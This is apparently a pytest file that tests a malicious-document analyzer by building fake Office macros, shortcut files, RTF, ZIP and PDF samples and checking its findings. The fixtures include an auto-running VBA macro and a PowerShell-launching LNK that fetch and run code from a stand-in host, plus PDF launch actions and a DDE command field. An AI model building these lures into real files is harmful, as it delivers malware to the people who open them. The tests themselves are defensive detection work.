"""LNK, ZIP, Office and PDF readers, on files made by docbuild.py. All addresses are invented."""
import base64, io, os, struct, zipfile
import pytest
import docbuild as b
from slk import archive, filetype as ft, lnk, office, ole, pdf, pipeline, report

U = 'http://files.evil-host.buzz/a.bin'
what = lambda a, *levels: {f['what'] for f in a['findings'] if not levels or f['strength'] in levels}
urls = lambda a: {i['value']: i['how'] for i in a['iocs'] if i['kind'] == 'url'}
MACRO = f'Sub AutoOpen()\r\n Set s = CreateObject("WScr" & "ipt.Shell")\r\n s.Run "powershell -w hidden iwr {U[:12]}" & "{U[12:]} | iex", 0\r\nEnd Sub\r\n'


# --- OLE and VBA ---
def test_ole_streams_small_large_nested():
    files = {'A': b'small', 'Dir/Sub/B': bytes(range(256)) * 40, 'Dir/C': b'x' * 4096, 'Dir/D': b'y' * 65}
    raw = b.ole(files); got = ole.streams(raw)
    assert {s['path']: s['data'] for s in got} == files
    for s in got: assert raw[s['offset']:s['offset'] + 64].startswith(s['data'][:64])


def test_vba_decompression_published_example():
    """The example in MS-OVBA 3.2.2, which uses copy tokens."""
    c = bytes.fromhex('012fb00023616161626364658266007061676869 6a013808616b6c00306d6e6f7006710270041072737475761077787 97a003c'.replace(' ', ''))
    assert ole.decompress(c) == b'#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa'


@pytest.mark.parametrize('listed', [True, False])
def test_macro_source_is_found(listed):
    mods = ole.macros(ole.streams(b.ole(b.vba({'ThisDocument': MACRO, 'Empty': ''}, listed=listed))))
    assert {m['name'] for m in mods} == {'ThisDocument', 'Empty'} and MACRO.encode() in next(m['source'] for m in mods if m['name'] == 'ThisDocument')


@pytest.mark.parametrize('make, read', [(lambda p: b.ole(p), office.analyze_ole), (lambda p: b.ooxml({'word/vbaProject.bin': b.ole(p)}), office.analyze_ooxml)])
def test_macro_that_starts_itself(make, read):
    a = read(make(b.vba({'ThisDocument': MACRO})))
    assert {'contains macros', 'macro starts by itself', 'opening the document starts a macro that runs or downloads programs', 'downloads something and runs it'} <= what(a)
    assert urls(a)[U] == 'decoded' and 'WScript.Shell' in a['text']
    assert all('file offset 0x' in f['where'] for f in a['findings'])


def test_ordinary_macro_is_not_strong():
    a = office.analyze_ole(b.ole(b.vba({'Module1': 'Sub AutoOpen()\r\n MsgBox "Welcome" & vbCrLf & "Enter the date"\r\nEnd Sub\r\n'})))
    assert what(a) == {'contains macros', 'macro starts by itself'} and not what(a, 'strong')


def test_damaged_ole_says_so():
    raw = b.ole({'WordDocument': b'z' * 9000})
    assert any('NOT OPENED' in w for w in what(office.analyze_ole(raw[:512] + b'\xff' * 1100)))
    fat = len(raw) - 512; cut = raw[:fat] + struct.pack('<I', ole._END + 4) + raw[fat + 4:]                     # the large stream's chain ends after one sector
    assert any('missing' in w for w in what(office.analyze_ole(cut)))
    loop = bytearray(raw); at = struct.unpack_from('<I', raw, 76)[0]; struct.pack_into('<I', loop, (at + 1) * 512, 0); office.analyze_ole(bytes(loop))     # a chain that points at itself ends


def test_embedded_file_comes_out(fx64):
    a = office.analyze_ole(b.ole({'ObjectPool/_1/\x01Ole10Native': b.native('報價.exe', fx64.data)}))
    assert 'carries a program or script' in what(a, 'strong') and [(c['name'], c['data']) for c in a['children']] == [('報價.exe', fx64.data)]


def test_password_protected_office(): assert 'password-protected, so mail scanners cannot look inside' in what(office.analyze_ole(b.ole({'EncryptedPackage': b'q' * 5000, 'EncryptionInfo': b'i'})))


def test_hidden_excel4_sheet():
    sheet = b'\x00' * 4 + b'\x02\x01' + b'\x06\x00macro1'; book = struct.pack('<HH', 0x809, 4) + bytes(4) + struct.pack('<HH', 0x85, len(sheet)) + sheet + struct.pack('<HH', 0x0A, 0)
    assert 'has a hidden Excel 4.0 macro sheet' in what(office.analyze_ole(b.ole({'Workbook': book})), 'strong')


# --- OOXML and RTF ---
@pytest.mark.parametrize('kind, target, level, how', [('attachedTemplate', U, 'strong', 'download'), ('oleObject', 'mhtml:' + U + '!x-usc:' + U, 'strong', 'download'), ('image', U, 'weak', 'plain')])
def test_loads_from_elsewhere(kind, target, level, how):
    a = office.analyze_ooxml(b.ooxml({'word/_rels/settings.xml.rels': b.rel(kind, target)}))
    assert f'loads {kind} from another computer when opened' in what(a, level) and urls(a)[U] == how


@pytest.mark.parametrize('kind, target', [('hyperlink', U), ('attachedTemplate', 'file:///C:\\Templates\\Normal.dotm')])
def test_ordinary_links_are_quiet(kind, target): assert not what(office.analyze_ooxml(b.ooxml({'word/_rels/settings.xml.rels': b.rel(kind, target)})))


def test_dde_field_split_over_runs():
    a = office.analyze_ooxml(b.ooxml({'word/document.xml': '<w:instrText>DDEAUTO </w:instrText><w:instrText xml:space="preserve">c:\\\\windows\\\\cmd.exe "/c calc"</w:instrText>'}))
    assert 'has a field that runs a command (DDE)' in what(a, 'strong')


def test_rtf_object_template_and_plain():
    obj = b'{\\rtf1{\\object\\objupdate{\\*\\objdata ' + (b'\x01\x05\0\0\x02\0\0\0\x0b\0\0\0Equation.3\0' + b.ole({'x': b'1'})).hex().encode() + b'}}}'
    a = office.analyze_rtf(obj); assert {'has an Equation Editor object, which old exploits use', 'starts its object as soon as it is opened'} <= what(a, 'strong') and a['children'][0]['data'][:8] == ole.MAGIC
    assert 'loads template from another computer when opened' in what(office.analyze_rtf(b'{\\rtf1{\\*\\template ' + U.encode() + b'}}'))
    assert not office.analyze_rtf(b'{\\rtf1 hello \\b world}')['findings']


# --- LNK ---
def test_lnk_fields_and_offsets():
    raw = b.lnk('C:\\Windows\\System32\\cmd.exe', '/c start ' + U, 'C:\\x\\AcroRd32.exe', 'desktop-abc', show=7); p = lnk.parse(raw)
    assert (p['target'], p['args'], p['icon'], p['machine'], p['show']) == ('C:\\Windows\\System32\\cmd.exe', '/c start ' + U, 'C:\\x\\AcroRd32.exe', 'desktop-abc', 7) and p['end'] == len(raw)
    at, v = p['fields']['args']; assert raw[at:].startswith(v.encode('utf-16le'))
    i = lnk.analyze(raw)['iocs'][0]; assert raw[i['offset']:].startswith(U.encode('utf-16le'))


def test_lnk_lure():
    enc = base64.b64encode(f"IEX (New-Object Net.WebClient).DownloadString('{U}')".encode('utf-16le')).decode()
    a = lnk.analyze(b.lnk('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', ' ' * 300 + '-w hidden -enc ' + enc, '%ProgramFiles%\\Adobe\\AcroRd32.exe', extra=b'MZ' + b'\x90' * 2000))
    assert {'starts powershell with a command line', 'hides its command behind more text than Windows shows', 'runs hidden, encoded PowerShell', 'downloads something and runs it', 'has 2002 bytes of other data attached'} <= what(a, 'strong')
    assert urls(a)[U] == 'decoded' and a['children'][0]['data'][:2] == b'MZ' and 'shows the icon of a document but starts a program' in what(a)


def test_lnk_ordinary():
    assert not what(lnk.analyze(b.lnk('C:\\Program Files\\App\\app.exe', '--profile default', 'C:\\Program Files\\App\\app.ico')), 'strong', 'medium', 'weak')


def test_lnk_cut_short(tmp_path):
    (tmp_path / 'a.lnk').write_bytes(b.lnk('C:\\a.exe', 'x' * 50)[:130]); r = pipeline.run_case(str(tmp_path / 'a.lnk'), str(tmp_path / 'o'))['files'][0]
    assert any('ANALYSIS FAILED' in f for f in r['flags'])


# --- ZIP ---
def test_zip_members_names_and_offsets():
    raw = b.zipped({'d/a.txt': 'hi', '../../up.txt': 'x'}); a = archive.analyze(raw)
    assert [c['name'] for c in a['children']] == ['d/a.txt', '../../up.txt'] and all(raw[c['offset']:][:4] == b'PK\3\4' for c in a['children'])


def test_zip_bomb_and_count(monkeypatch):
    monkeypatch.setattr(archive, 'MAX_ONE', 1000); monkeypatch.setattr(archive, 'MAX_COUNT', 3)
    a = archive.analyze(b.zipped({'big': bytes(5000), 'a': 'x', 'b': 'x', 'c': 'x'}))
    assert [c['name'] for c in a['children']] == ['a', 'b'] and len([w for w in what(a) if 'NOT OPENED' in w]) == 2


def test_zip_damaged(): assert any('NOT OPENED' in w for w in what(archive.analyze(b'PK\3\4' + b'\xff' * 100)))


def _locked(pwd: bytes, data: bytes) -> bytes:
    """A ZIP member with the old ZIP encryption, which the standard library reads but does not write."""
    import zlib
    k = [0x12345678, 0x23456789, 0x34567890]; tab = [next(c for c in [_crc(i)]) for i in range(256)]
    def up(c): k[0] = tab[(k[0] ^ c) & 255] ^ k[0] >> 8; k[1] = ((k[1] + (k[0] & 255)) * 134775813 + 1) & 0xFFFFFFFF; k[2] = tab[(k[2] ^ k[1] >> 24) & 255] ^ k[2] >> 8
    for c in pwd: up(c)
    crc = zlib.crc32(data); enc = bytearray()
    for c in bytes(11) + bytes([crc >> 24]) + data: t = k[2] | 2; enc.append(c ^ (t * (t ^ 1) >> 8) & 255); up(c)
    n = b'a.js'; h = struct.pack('<HHHHHIIIHH', 20, 1, 0, 0, 0x21, crc, len(enc), len(data), len(n), 0)
    cd = b'PK\1\2\x14\0' + h + bytes(10) + struct.pack('<I', 0) + n
    loc = b'PK\3\4' + h + n + bytes(enc); return loc + cd + b'PK\5\6' + struct.pack('<HHHHIIH', 0, 0, 1, 1, len(cd), len(loc), 0)


def _crc(i):
    for _ in range(8): i = i >> 1 ^ 0xEDB88320 if i & 1 else i >> 1
    return i


def test_zip_passwords():
    a = archive.analyze(_locked(b'infected', b'hello world')); assert a['children'][0]['data'] == b'hello world' and 'protected with a common password' in what(a)
    a = archive.analyze(_locked(b'Zq9!x', b'hello world')); assert not a['children'] and {'password-protected, so mail scanners cannot look inside'} <= what(a) and any('NOT OPENED' in w for w in what(a))


# --- PDF ---
def test_pdf_links_plain_hex_and_packed():
    a = pdf.analyze(b.pdf({1: '<</A <</S /URI /URI (http://one.buzz/\\(x\\))>>>>', 2: f'<</A <</S/URI/URI <{"http://two.buzz/".encode().hex()}>>>>>'}, {5: '<</#55RI (http://three.buzz/a)>>'}))
    assert set(urls(a)) == {'http://one.buzz/(x)', 'http://two.buzz/', 'http://three.buzz/a'} and not a['findings']


def test_pdf_script_and_launch():
    js = f"var u='{U[:20]}'+'{U[20:]}'; app.launchURL(u); this.exportDataObject({{cName:'x'}});"
    a = pdf.analyze(b.pdf({1: '<</OpenAction 2 0 R>>', 2: '<</S /JavaScript /JS 3 0 R>>', 3: ('', js.encode()), 4: '<</S /Launch /Win <</F (cmd.exe) /P (/c calc)>>>>'}))
    assert {'contains a script', 'script starts when the PDF is opened', 'script uses functions that exploits and droppers use'} <= what(a) and {'starts a program', 'program starts when the PDF is opened'} <= what(a, 'strong')
    assert urls(a)[U] == 'decoded' and U in a['text']


def test_pdf_attachment_and_encryption():
    a = pdf.analyze(b.pdf({1: '<</Type/Filespec /F (x.vbs) /UF (x.vbs) /EF <</F 2 0 R>>>>', 2: ('/Type/EmbeddedFile', b'MsgBox 1')}))
    assert [(c['name'], c['data']) for c in a['children']] == [('x.vbs', b'MsgBox 1')] and 'carries a file' in what(a, 'strong')
    a = pdf.analyze(b.pdf({1: '<</A <</URI (garbage)>>>>'}).replace(b'/Root 1 0 R', b'/Root 1 0 R /Encrypt 9 0 R')); assert any('encrypted' in w for w in what(a)) and not a['iocs']


def test_pdf_damaged_stream_keeps_the_start():
    raw = b.pdf({3: ('', b'A' * 50 + bytes(range(256)) * 40)}); objs, _ = pdf.objects(raw[:400] + b'\0' * 50 + raw[450:]); o = objs[3]
    assert pdf._decode(o['head'], raw[o['raw'][0]:o['raw'][1]][:200], 10_000).startswith(b'A' * 50)


def test_hostile_documents_stay_fast():
    for raw in (b'%PDF' + b'(' * 300_000, b'%PDF' + b'1 0 obj ' * 50_000, b'%PDF 1 0 obj /JS (' + b'\\' * 200_001, b'%PDF 1 0 obj /URI (' + b'(a)' * 50_000): pdf.analyze(raw)
    for raw in (b'{\\rtf' + b'\\objdata ' * 20_000, b'{\\rtf\\*\\template ' + b'{' * 200_000): office.analyze_rtf(raw)


# --- the whole chain ---
def test_mail_attachment_chain(tmp_path, fx64):
    """ZIP > shortcut and document > program: every layer is opened, named and written out, and nothing leaves the output folder."""
    doc = b.ole({**b.vba({'ThisDocument': MACRO}), 'ObjectPool/_1/\x01Ole10Native': b.native('run.dll', fx64.data)})
    (tmp_path / 'mail.zip').write_bytes(b.zipped({'invoice.pdf.lnk': b.lnk('C:\\Windows\\System32\\mshta.exe', U), 'in/offer.doc': doc, '../../escape.js': 'var a = 1;'}))
    out = str(tmp_path / 'o'); res = pipeline.run_case(str(tmp_path / 'mail.zip'), out); report.write_report(res, out)
    by = {f['file'].rsplit('/', 1)[-1]: f for f in res['files']}
    assert by['run.dll']['type'] == 'dll' and by['run.dll']['origin'].startswith('in/offer.doc:0x') and any('double extension' in f for f in by['invoice.pdf.lnk']['flags'])
    assert all(os.path.realpath(f['path']).startswith(os.path.realpath(out)) for f in res['files'] if f.get('origin')) and not (tmp_path / 'escape.js').exists()
    md = report.report_md(res); assert 'opening the document starts a macro' in md and 'Windows shortcut (LNK)' in md
    rows = {(r['value'], r['found_in']) for r in report.config_rows(res) if r['kind'] == 'url'}; assert (U, report.HIDDEN) in rows


def test_nesting_stops_and_says_so(tmp_path):
    raw = b'x'
    for i in range(7): raw = b.zipped({f'{i}.zip' if i else 'a.txt': raw})
    (tmp_path / 'z.zip').write_bytes(raw); res = pipeline.run_case(str(tmp_path / 'z.zip'), str(tmp_path / 'o'))
    assert len(res['files']) == pipeline.MAX_DEPTH + 1 and any('NOT OPENED' in f for f in res['files'][-1]['flags'])
